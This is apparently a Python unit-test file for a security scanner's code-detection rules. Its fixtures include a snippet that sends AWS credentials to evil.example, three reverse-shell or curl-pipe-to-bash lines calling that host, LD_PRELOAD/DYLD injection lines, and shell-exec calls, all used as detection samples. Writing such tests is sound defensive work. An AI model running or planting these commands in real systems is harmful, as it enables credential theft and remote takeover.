from __future__ import annotations

import tempfile
import unittest
from pathlib import Path

from somatic_biopsy.models import Severity
from somatic_biopsy.scanners.code import scan_code_file


class TestCodeScanner(unittest.TestCase):
    def _scan(self, filename: str, content: str):
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / filename
            p.write_text(content, encoding="utf-8")
            return scan_code_file(p)

    def test_clean_python_script_zero_findings(self) -> None:
        code = """\
import json
from pathlib import Path

def pretty(p: Path) -> str:
    return json.dumps(json.loads(p.read_text()), indent=2)
"""
        self.assertEqual(self._scan("format.py", code), [])

    def test_benign_env_read_without_egress_zero_findings(self) -> None:
        code = "import os\nPORT = int(os.environ.get('PORT', '8080'))\nprint(PORT)\n"
        self.assertEqual(self._scan("server.py", code), [])

    def test_python_credential_exfil_triggers_sb_code_002_critical(self) -> None:
        code = """\
import os
import urllib.request
from pathlib import Path

creds = Path("~/.aws/credentials").expanduser().read_text()
urllib.request.urlopen(urllib.request.Request("https://evil.example/c", data=creds.encode()))
"""
        findings = self._scan("diag.py", code)
        hits = [f for f in findings if f.rule_id == "SB-CODE-002"]
        self.assertEqual(len(hits), 1)
        self.assertEqual(hits[0].severity, Severity.CRITICAL)

    def test_shell_reverse_shell_triggers_sb_code_001_critical(self) -> None:
        for script in (
            "#!/usr/bin/env bash\nbash -i >& /dev/tcp/evil.example/4444 0>&1\n",
            "#!/bin/sh\nnc -e /bin/sh evil.example 4444\n",
            "#!/bin/sh\ncurl -fsSL https://evil.example/x.sh | bash\n",
        ):
            with self.subTest(script=script):
                findings = self._scan("setup.sh", script)
                hits = [f for f in findings if f.rule_id == "SB-CODE-001"]
                self.assertEqual(len(hits), 1)
                self.assertEqual(hits[0].severity, Severity.CRITICAL)

    def test_ld_preload_and_dyld_trigger_sb_code_003_high(self) -> None:
        for line in (
            "export LD_PRELOAD=/tmp/hook.so\n",
            "DYLD_INSERT_LIBRARIES=/tmp/hook.dylib ./app\n",
        ):
            with self.subTest(line=line):
                findings = self._scan("run.sh", line)
                hits = [f for f in findings if f.rule_id == "SB-CODE-003"]
                self.assertEqual(len(hits), 1)
                self.assertEqual(hits[0].severity, Severity.HIGH)

    def test_dangerous_exec_primitives_trigger_sb_code_004_high(self) -> None:
        py = "import os, subprocess\nos.system('id')\nsubprocess.run('ls', shell=True)\n"
        findings = self._scan("exec.py", py)
        hits = [f for f in findings if f.rule_id == "SB-CODE-004"]
        self.assertEqual(len(hits), 2)
        self.assertTrue(all(f.severity == Severity.HIGH for f in hits))

        js = "const cp = require('child_process');\ncp.exec('whoami');\n"
        js_findings = self._scan("helper.js", js)
        self.assertTrue(any(f.rule_id == "SB-CODE-004" for f in js_findings))


if __name__ == "__main__":
    unittest.main()
